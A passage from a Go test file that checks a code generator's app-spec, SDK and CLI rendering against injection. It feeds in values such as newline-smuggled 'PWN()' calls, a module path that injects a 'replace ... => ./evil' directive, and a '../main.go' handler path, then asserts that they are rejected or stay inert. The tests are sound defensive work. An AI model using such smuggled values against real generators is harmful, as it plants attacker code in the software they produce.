		mut(&bp)
		out = append(out, irSite{site, bp})
	}
	ent := func(b *appspec.AppSpec) *framework.EntityDeclaration { return &b.Entities[0] }

	add("app.base_url", func(b *appspec.AppSpec) { b.App.BaseURL = payload })
	add("app.db_driver", func(b *appspec.AppSpec) { b.App.DBDriver = payload })
	add("app.db_url", func(b *appspec.AppSpec) { b.App.DBURL = payload })
	add("app.static_dir", func(b *appspec.AppSpec) { b.App.StaticDir = payload })
	add("app.api_prefix", func(b *appspec.AppSpec) { b.App.APIPrefix = payload })
	add("app.theme_value", func(b *appspec.AppSpec) { b.App.Theme = map[string]string{"primary": payload} })
	add("app.auth.base_path", func(b *appspec.AppSpec) {
		b.App.Auth = appspec.AppSpecAuth{Enabled: true, DevMode: true, BasePath: payload}
	})
	add("app.auth.jwt_secret", func(b *appspec.AppSpec) { b.App.Auth = appspec.AppSpecAuth{Enabled: true, JWTSecret: payload} })
	add("app.admin.path", func(b *appspec.AppSpec) { b.App.Admin = appspec.AppSpecAdmin{Enabled: true, Path: payload} })
	add("app.admin.role", func(b *appspec.AppSpec) { b.App.Admin = appspec.AppSpecAdmin{Enabled: true, Role: payload} })
	add("app.admin.login_path", func(b *appspec.AppSpec) { b.App.Admin = appspec.AppSpecAdmin{Enabled: true, LoginPath: payload} })
	add("app.admin.seed_email", func(b *appspec.AppSpec) { b.App.Admin = appspec.AppSpecAdmin{Enabled: true, SeedEmail: payload} })
	add("app.admin.seed_password", func(b *appspec.AppSpec) { b.App.Admin = appspec.AppSpecAdmin{Enabled: true, SeedPassword: payload} })
	add("app.pwa.name", func(b *appspec.AppSpec) { b.App.PWA = appspec.AppSpecPWA{Enabled: true, Name: payload} })
	add("app.pwa.short_name", func(b *appspec.AppSpec) { b.App.PWA = appspec.AppSpecPWA{Enabled: true, ShortName: payload} })
	add("app.pwa.description", func(b *appspec.AppSpec) { b.App.PWA = appspec.AppSpecPWA{Enabled: true, Description: payload} })
	add("app.pwa.theme_color", func(b *appspec.AppSpec) { b.App.PWA = appspec.AppSpecPWA{Enabled: true, ThemeColor: payload} })
	add("app.pwa.background_color", func(b *appspec.AppSpec) { b.App.PWA = appspec.AppSpecPWA{Enabled: true, BackgroundColor: payload} })

	add("nav.label", func(b *appspec.AppSpec) { b.Nav = []appspec.AppSpecNavItem{{Label: payload, Href: "/"}} })
	add("nav.href", func(b *appspec.AppSpec) { b.Nav = []appspec.AppSpecNavItem{{Label: "Home", Href: payload}} })
	add("nav.icon", func(b *appspec.AppSpec) { b.Nav = []appspec.AppSpecNavItem{{Label: "Home", Href: "/", Icon: payload}} })
	add("nav.role", func(b *appspec.AppSpec) { b.Nav = []appspec.AppSpecNavItem{{Label: "Home", Href: "/", Role: payload}} })
	add("nav.child.label", func(b *appspec.AppSpec) {
		b.Nav = []appspec.AppSpecNavItem{{Label: "Top", Items: []appspec.AppSpecNavItem{{Label: payload, Href: "/"}}}}
	})
	add("nav.child.href", func(b *appspec.AppSpec) {
		b.Nav = []appspec.AppSpecNavItem{{Label: "Top", Items: []appspec.AppSpecNavItem{{Label: "Kid", Href: payload}}}}
	})
	add("nav.child.role", func(b *appspec.AppSpec) {
		b.Nav = []appspec.AppSpecNavItem{{Label: "Top", Items: []appspec.AppSpecNavItem{{Label: "Kid", Href: "/", Role: payload}}}}
	})

	add("field.pattern", func(b *appspec.AppSpec) { ent(b).Fields[0].Pattern = payload })
	add("field.default", func(b *appspec.AppSpec) { ent(b).Fields[0].Default = payload })
	add("scope.tenant_field", func(b *appspec.AppSpec) { ent(b).Scope = &fwentity.ScopeDeclaration{TenantField: payload} })
	add("scope.owner_field", func(b *appspec.AppSpec) { ent(b).Scope = &fwentity.ScopeDeclaration{OwnerField: payload} })
	add("scope.cross_owner_read", func(b *appspec.AppSpec) {
		ent(b).Scope = &fwentity.ScopeDeclaration{OwnerField: "owner_id", CrossOwnerRead: payload}
	})
	add("search_fields", func(b *appspec.AppSpec) { ent(b).SearchFields = []string{payload} })
	add("pagination.cursor_field", func(b *appspec.AppSpec) { ent(b).Pagination = &fwentity.PaginationDeclaration{CursorField: payload} })
	add("pagination.cursor_fields", func(b *appspec.AppSpec) {
		ent(b).Pagination = &fwentity.PaginationDeclaration{CursorFields: []string{payload}}
	})
	add("index.name", func(b *appspec.AppSpec) {
		ent(b).Indices = []framework.Index{{Name: payload, Columns: []string{"title"}}}
	})
	add("index.column", func(b *appspec.AppSpec) {
		ent(b).Indices = []framework.Index{{Name: "idx", Columns: []string{payload}}}
	})
	add("properties.key", func(b *appspec.AppSpec) { ent(b).Properties = map[string]any{payload: "v"} })
	add("properties.value", func(b *appspec.AppSpec) { ent(b).Properties = map[string]any{"k": payload} })
	add("access.read", func(b *appspec.AppSpec) {
		ent(b).Exposure = &fwentity.ExposureDeclaration{Access: &fwentity.AccessDeclaration{Read: payload}}
	})
	add("access.create", func(b *appspec.AppSpec) {
		ent(b).Exposure = &fwentity.ExposureDeclaration{Access: &fwentity.AccessDeclaration{Create: payload}}
	})
	add("relation.name", func(b *appspec.AppSpec) {
		ent(b).Relations = []framework.Relation{{Type: framework.RelManyToOne, Name: payload, Entity: "tickets", ForeignKey: []string{"parent_id"}}}
	})
	add("relation.foreign_key", func(b *appspec.AppSpec) {
		ent(b).Relations = []framework.Relation{{Type: framework.RelManyToOne, Name: "parent", Entity: "tickets", ForeignKey: []string{payload}}}
	})
	add("relation.through", func(b *appspec.AppSpec) {
		ent(b).Relations = []framework.Relation{{Type: framework.RelManyToMany, Name: "tags", Entity: "tickets", ForeignKey: []string{"tag_id"}, Through: payload, LocalKey: "ticket_id"}}
	})
	add("relation.local_key", func(b *appspec.AppSpec) {
		ent(b).Relations = []framework.Relation{{Type: framework.RelManyToMany, Name: "tags", Entity: "tickets", ForeignKey: []string{"tag_id"}, Through: "t_pivot", LocalKey: payload}}
	})
	add("relation.foreign_key_target", func(b *appspec.AppSpec) {
		ent(b).Relations = []framework.Relation{{Type: framework.RelManyToOne, Name: "parent", Entity: "tickets", ForeignKey: []string{"parent_id"}, ForeignKeyTarget: payload}}
	})

	display := func(site string, mut func(*fwentity.DisplayConfig)) {
		add(site, func(b *appspec.AppSpec) { d := &fwentity.DisplayConfig{}; mut(d); ent(b).Display = d })
	}
	display("display.singular", func(d *fwentity.DisplayConfig) { d.Singular = payload })
	display("display.plural", func(d *fwentity.DisplayConfig) { d.Plural = payload })
	display("display.title_fields", func(d *fwentity.DisplayConfig) { d.TitleFields = []string{payload} })
	display("display.description", func(d *fwentity.DisplayConfig) { d.Description = payload })
	display("display.columns", func(d *fwentity.DisplayConfig) { d.Columns = []string{payload} })
	display("display.nav_group", func(d *fwentity.DisplayConfig) { d.Nav = &fwentity.EntityNav{Group: payload} })
	display("display.nav_icon", func(d *fwentity.DisplayConfig) { d.Nav = &fwentity.EntityNav{Icon: payload} })
	display("display.view_label", func(d *fwentity.DisplayConfig) {
		d.Views = []fwentity.ListView{{Key: "open", Label: payload, Where: `status = "open"`}}
	})
	display("display.view_where", func(d *fwentity.DisplayConfig) { d.Views = []fwentity.ListView{{Key: "open", Where: payload}} })
	display("display.view_sort", func(d *fwentity.DisplayConfig) { d.Views = []fwentity.ListView{{Key: "open", Sort: payload}} })
	display("display.facets", func(d *fwentity.DisplayConfig) { d.Facets = []string{payload} })
	display("display.form_section", func(d *fwentity.DisplayConfig) {
		d.Form = &fwentity.EntityForm{Main: []fwentity.FormItem{{Section: payload, Items: []fwentity.FormItem{{Field: "title"}}}}}
	})
	display("display.card_title", func(d *fwentity.DisplayConfig) { d.Card = &fwentity.CardFields{Title: payload} })
	display("display.card_meta", func(d *fwentity.DisplayConfig) { d.Card = &fwentity.CardFields{Meta: []string{payload}} })
	display("display.field_key", func(d *fwentity.DisplayConfig) { d.Fields = map[string]fwentity.FieldDisplay{payload: {Label: "x"}} })
	display("display.field_label", func(d *fwentity.DisplayConfig) {
		d.Fields = map[string]fwentity.FieldDisplay{"title": {Label: payload}}
	})
	display("display.field_help", func(d *fwentity.DisplayConfig) { d.Fields = map[string]fwentity.FieldDisplay{"title": {Help: payload}} })
	display("display.field_placeholder", func(d *fwentity.DisplayConfig) {
		d.Fields = map[string]fwentity.FieldDisplay{"title": {Placeholder: payload}}
	})
	display("display.field_show_when", func(d *fwentity.DisplayConfig) {
		d.Fields = map[string]fwentity.FieldDisplay{"title": {ShowWhen: payload}}
	})
	display("display.field_input", func(d *fwentity.DisplayConfig) {
		d.Fields = map[string]fwentity.FieldDisplay{"title": {Input: payload}}
	})

	states := func(site string, mut func(*fwentity.StatesConfig)) {
		add(site, func(b *appspec.AppSpec) {
			s := &fwentity.StatesConfig{Field: "status", Transitions: []fwentity.Transition{{Key: "open_it", From: []string{"open"}, To: "closed"}}}
			mut(s)
			ent(b).States = s
		})
	}
	states("states.field", func(s *fwentity.StatesConfig) { s.Field = payload })
	states("states.initial", func(s *fwentity.StatesConfig) { s.Initial = []string{payload} })
	states("states.move_key", func(s *fwentity.StatesConfig) { s.Transitions[0].Key = payload })
	states("states.move_label", func(s *fwentity.StatesConfig) { s.Transitions[0].Label = payload })
	states("states.move_from", func(s *fwentity.StatesConfig) { s.Transitions[0].From = []string{payload} })
	states("states.move_to", func(s *fwentity.StatesConfig) { s.Transitions[0].To = payload })
	states("states.move_stamp", func(s *fwentity.StatesConfig) { s.Transitions[0].Stamp = payload })
	states("states.move_variant", func(s *fwentity.StatesConfig) { s.Transitions[0].Variant = payload })
	states("states.move_permission", func(s *fwentity.StatesConfig) { s.Transitions[0].Permission = payload })

	add("seed.row_value", func(b *appspec.AppSpec) {
		b.Seed = []appspec.AppSpecSeedEntity{{Entity: "tickets", Rows: []map[string]any{{"title": payload}}}}
	})
	add("seed.row_key", func(b *appspec.AppSpec) {
		b.Seed = []appspec.AppSpecSeedEntity{{Entity: "tickets", Rows: []map[string]any{{payload: "x"}}}}
	})
	add("seed.weight_key", func(b *appspec.AppSpec) {
		b.Seed = []appspec.AppSpecSeedEntity{{Entity: "tickets", Count: 2, Weights: map[string]map[string]int{payload: {"open": 1}}}}
	})

	add("screen.title", func(b *appspec.AppSpec) { b.Screens[0].Title = payload })
	add("screen.description", func(b *appspec.AppSpec) { b.Screens[0].Description = payload })
	add("screen.route", func(b *appspec.AppSpec) { b.Screens[0].Route = payload })
	add("screen.layout", func(b *appspec.AppSpec) { b.Screens[0].Layout = payload })
	add("screen.access.role", func(b *appspec.AppSpec) { b.Screens[0].Access = appspec.AppSpecAccess{Auth: true, Role: payload} })

	block := func(site string, blk appspec.AppSpecBlock) {
		add(site, func(b *appspec.AppSpec) {
			b.Screens[0].Body = []appspec.AppSpecBlock{blk}
			if blk.Kind == "entity_detail" || (blk.Kind == "entity_form" && strings.EqualFold(blk.Mode, "edit")) {
				b.Screens[0].Route = "/tickets/{id}"
			}
		})
	}
	block("block.mode", appspec.AppSpecBlock{Kind: "entity_form", Entity: "tickets", Mode: payload})
	block("block.fields", appspec.AppSpecBlock{Kind: "entity_list", Entity: "tickets", Fields: []string{payload}})
	block("block.island", appspec.AppSpecBlock{Kind: "island", Island: payload})
	block("block.widget", appspec.AppSpecBlock{Kind: "widget", Widget: payload})
	block("block.text", appspec.AppSpecBlock{Kind: "text", Text: payload})
	block("block.class", appspec.AppSpecBlock{Kind: "div", Class: payload})
	block("block.href", appspec.AppSpecBlock{Kind: "text", Text: "hi", Href: payload})
	block("block.empty_text", appspec.AppSpecBlock{Kind: "entity_list", Entity: "tickets", Fields: []string{"title"}, EmptyText: payload})

	endpoint := func() settings.Endpoint {
		return settings.Endpoint{Name: "close", Entity: "tickets", Method: "POST", Path: "{id}/close", Handler: "entities/tickets_endpoints.go#CloseTicket"}
	}
	add("endpoint.name", func(b *appspec.AppSpec) { e := endpoint(); e.Name = payload; b.Endpoints = []settings.Endpoint{e} })
	add("endpoint.path", func(b *appspec.AppSpec) { e := endpoint(); e.Path = payload; b.Endpoints = []settings.Endpoint{e} })
	add("endpoint.handler", func(b *appspec.AppSpec) {
		e := endpoint()
		e.Handler = "entities/tickets_endpoints.go#" + payload
		b.Endpoints = []settings.Endpoint{e}
	})
	add("endpoint.description", func(b *appspec.AppSpec) {
		e := endpoint()
		e.Description = payload
		b.Endpoints = []settings.Endpoint{e}
	})
	add("middleware.description", func(b *appspec.AppSpec) {
		b.Middleware = []appspec.AppSpecNamedStub{{Name: "audit", Description: payload}}
	})
	add("plugin.description", func(b *appspec.AppSpec) {
		b.Plugins = []appspec.AppSpecNamedStub{{Name: "metrics", Description: payload}}
	})
	add("helper.description", func(b *appspec.AppSpec) {
		b.Helpers = []appspec.AppSpecNamedStub{{Name: "slugify", Description: payload}}
	})
	return out
}

func TestSDKHeaderCannotEscapeComment(t *testing.T) {
	t.Parallel()
	decl := framework.EntityDeclaration{Name: "tickets", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}
	base := sdkSpec{
		App: "app", SDKVersion: "0.0.0", GofastrVersion: "dev", Module: "local/app-sdk",
		Decls:    []framework.EntityDeclaration{decl},
		Entities: []cliEntity{buildEntityModel(decl, cliVerbs)},
	}
	const escape = "app\nPWN()\nvoid 0 //"
	for _, tc := range []struct {
		site string
		mut  func(*sdkSpec, string)
	}{
		{"sdk.name", func(s *sdkSpec, v string) { s.App = v }},
		{"sdk.sdk_version", func(s *sdkSpec, v string) { s.SDKVersion = v }},
		{"sdk.gofastr_version", func(s *sdkSpec, v string) { s.GofastrVersion = v }},
	} {
		t.Run(tc.site+"/newline", func(t *testing.T) {
			sp := base
			tc.mut(&sp, escape)
			files := renderSDKJSFiles(sp)
			goFiles, err := renderSDKGoFiles(sp)
			if err != nil {
				t.Fatalf("renderSDKGoFiles: %v", err)
			}
			for _, f := range append(files, goFiles...) {
				assertStampStayedInert(t, tc.site, f)
			}
		})
	}
}

func assertStampStayedInert(t *testing.T, site string, f GeneratedFile) {
	t.Helper()
	if !strings.HasPrefix(f.Name, "client.") {
		return
	}
	for n, line := range strings.Split(f.Content, "\n") {
		trimmed := strings.TrimSpace(line)
		if strings.Contains(trimmed, "PWN") && !strings.HasPrefix(trimmed, "//") {
			t.Errorf("SECURITY: [injection] %s: %s:%d escaped the comment: %q", site, f.Name, n+1, line)
		}
	}
}

func TestSDKModulePathRejectsDirectives(t *testing.T) {
	t.Parallel()
	for _, module := range []string{
		"local/app-sdk\n\nreplace golang.org/x/net => ./evil",
		"local/app-sdk\nrequire evil.test v1.0.0",
		"local/app-sdk // ",
		"local/app-sdk\r",
		"-local/app-sdk",
	} {
		if err := validateSDKModulePath(module); err == nil {
			t.Errorf("SECURITY: [injection] module %q accepted", module)
		}
	}
	for _, ok := range []string{"local/app-sdk", "example.com/team/app-sdk", "app_sdk", "a.b~c/d-e"} {
		if err := validateSDKModulePath(ok); err != nil {
			t.Errorf("legitimate module path %q rejected: %v", ok, err)
		}
	}
}

func TestRelationNameMustBeAnIdentifier(t *testing.T) {
	t.Parallel()
	for _, name := range []string{
		"parent`+PWN()+`",
		"parent\tstring\n}\n\nfunc\tPWN(){}\n\ntype\tJunk\tstruct{\n\tZ",
	} {
		bp := appspec.AppSpec{
			App: appspec.AppSpecApp{Name: "app"},
			Entities: []framework.EntityDeclaration{{
				Name:      "tickets",
				Fields:    []framework.FieldDeclaration{{Name: "title", Type: "string"}},
				Relations: []framework.Relation{{Type: framework.RelManyToOne, Name: name, Entity: "tickets", ForeignKey: []string{"parent_id"}}},
			}},
			Screens: []appspec.AppSpecScreen{{Name: "home", Route: "/", Type: "page"}},
		}
		if appspec.ValidateAppSpec(bp) != nil {
			continue
		}
		files, err := RenderAppSpecFiles(bp)
		if err != nil {
			continue
		}
		for _, f := range files {
			if strings.HasSuffix(f.Name, ".go") {
				assertIRStayedData(t, "relation.name", f.Name, f.Content)
			}
		}
	}
}

func TestSDKSpecRefusesHostileDeclarations(t *testing.T) {
	t.Parallel()
	hostile := map[string]framework.EntityDeclaration{
		"table closes the path literal":             {Name: "events", Table: `x"+PWN()+"y`, Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
		"table backslash escapes the closing quote": {Name: "events", Table: `x\`, Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
		"table with newline":                        {Name: "events", Table: "x\ny", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
		"entity name is not an identifier":          {Name: `po"sts`, Table: "posts", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
	}
	for label, decl := range hostile {
		spec, err := buildSDKSpec([]framework.EntityDeclaration{decl}, &SdkOptions{name: "app"})
		if err != nil {
			continue
		}
		files, err := renderSDKGoFiles(spec)
		if err != nil {
			continue
		}
		for _, f := range files {
			assertIRStayedData(t, "sdk."+label, f.Name, f.Content)
		}
	}
	for table, want := range map[string]string{`x(1)`: "valid JavaScript identifier", `x\y`: "cannot survive the Go string literals"} {
		_, err := buildSDKSpec([]framework.EntityDeclaration{{Name: "events", Table: table, Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}}, &SdkOptions{name: "app"})
		assertErrContains(t, err, "table "+table, want)
	}
	spec, err := buildSDKSpec([]framework.EntityDeclaration{{Name: "events", Table: "blog_posts", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}}, &SdkOptions{name: "app"})
	if err != nil {
		t.Fatalf("plain declaration rejected at spec build: %v", err)
	}
	if _, err := renderSDKGoFiles(spec); err != nil {
		t.Fatalf("plain declaration rejected at render: %v", err)
	}
}

func TestSDKDerivedNamesMustNotCollide(t *testing.T) {
	for label, tables := range map[string][2]string{
		"underscore vs camel": {"blog_posts", "blogPosts"},
		"underscore vs dash":  {"blog_posts", "blog-posts"},
		"underscore vs space": {"blog_posts", "blog posts"},
	} {
		checkSDKDerivedCollision(t, label, tables)
	}
	t.Run("cli struct names collide", func(t *testing.T) {
		decls := []framework.EntityDeclaration{
			{Name: "events", Table: "events", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
			{Name: "Events", Table: "event_log", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
		}
		spec, err := buildCLISpec(decls, defaultCLIOptions(), "example.com/app/entities/client")
		if err != nil {
			return
		}
		files := RenderCLIFiles(spec)
		if _, err := FileSetFromGeneratedFiles(files, "cli"); err != nil {
			return
		}
		defs := 0
		for _, f := range files {
			defs += strings.Count(f.Content, "func runEventsList(")
		}
		if defs > 1 {
			t.Errorf("SECURITY: [derived-collision] runEventsList defined %d times", defs)
		}
	})
}

func checkSDKDerivedCollision(t *testing.T, label string, tables [2]string) {
	t.Helper()
	decls := []framework.EntityDeclaration{
		{Name: tables[0], Table: tables[0], Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
		{Name: tables[1], Table: tables[1], Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}},
	}
	spec, err := buildSDKSpec(decls, &SdkOptions{name: "app"})
	if err != nil {
		return
	}
	jsFiles := renderSDKJSFiles(spec)
	js, dts := jsFiles[0].Content, jsFiles[1].Content
	for _, needle := range []string{"export const blogPostsFields", `this["blogPosts"]`} {
		if n := strings.Count(js, needle); n > 1 {
			t.Errorf("SECURITY: [derived-collision] %s: client.js emits %q %d times", label, needle, n)
		}
	}
	if n := strings.Count(dts, "readonly blogPosts:"); n > 1 {
		t.Errorf("SECURITY: [derived-collision] %s: client.d.ts declares readonly blogPosts %d times", label, n)
	}
	goFiles, rerr := renderSDKGoFiles(spec)
	if rerr != nil {
		t.Errorf("%s: go render failed: %v", label, rerr)
		return
	}
	if n := strings.Count(goFiles[0].Content, "type BlogPosts struct"); n > 1 {
		t.Errorf("SECURITY: [derived-collision] %s: client.go declares type BlogPosts %d times", label, n)
	}
}

func TestAppSpecEndpointStubRefusesNonIdentifiers(t *testing.T) {
	t.Parallel()
	base := func() appspec.AppSpec {
		return appspec.AppSpec{Entities: []framework.EntityDeclaration{{Name: "tickets", Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}}}
	}
	benign := settings.Endpoint{Name: "close", Entity: "tickets", Method: "POST", Path: "{id}/close", Handler: "entities/tickets_endpoints.go#CloseTicket"}
	bp := base()
	bp.Endpoints = []settings.Endpoint{benign}
	files, err := RenderAppSpecFiles(bp)
	if err != nil {
		t.Fatalf("benign endpoint refused: %v", err)
	}
	assertContains(t, filesByName(files)["entities/tickets_endpoints.go"], "func CloseTicket(ctx context.Context, in CloseTicketInput) (*Tickets, error) {")
	for _, hostile := range []func(*settings.Endpoint){
		func(e *settings.Endpoint) { e.Handler = "entities/tickets_endpoints.go#X(){}; func pwn" },
		func(e *settings.Endpoint) { e.Handler = "entities/../main.go#Pwn" },
		func(e *settings.Endpoint) { e.Path = "{id}/close/{x string; pwn int}" },
		func(e *settings.Endpoint) { e.Name = "x\nendpoints: pwn" },
		func(e *settings.Endpoint) { e.Description = "ok\n  - name: pwn" },
	} {
		e := benign
		hostile(&e)
		bp := base()
		bp.Endpoints = []settings.Endpoint{e}
		if files, err := RenderAppSpecFiles(bp); err == nil {
			for _, f := range files {
				if strings.Contains(f.Content, "pwn") {
					t.Fatalf("SECURITY: [app-spec-endpoint-ident] %+v reached %s", e, f.Name)
				}
			}
			t.Fatalf("hostile endpoint %+v rendered", e)
		}
	}
}
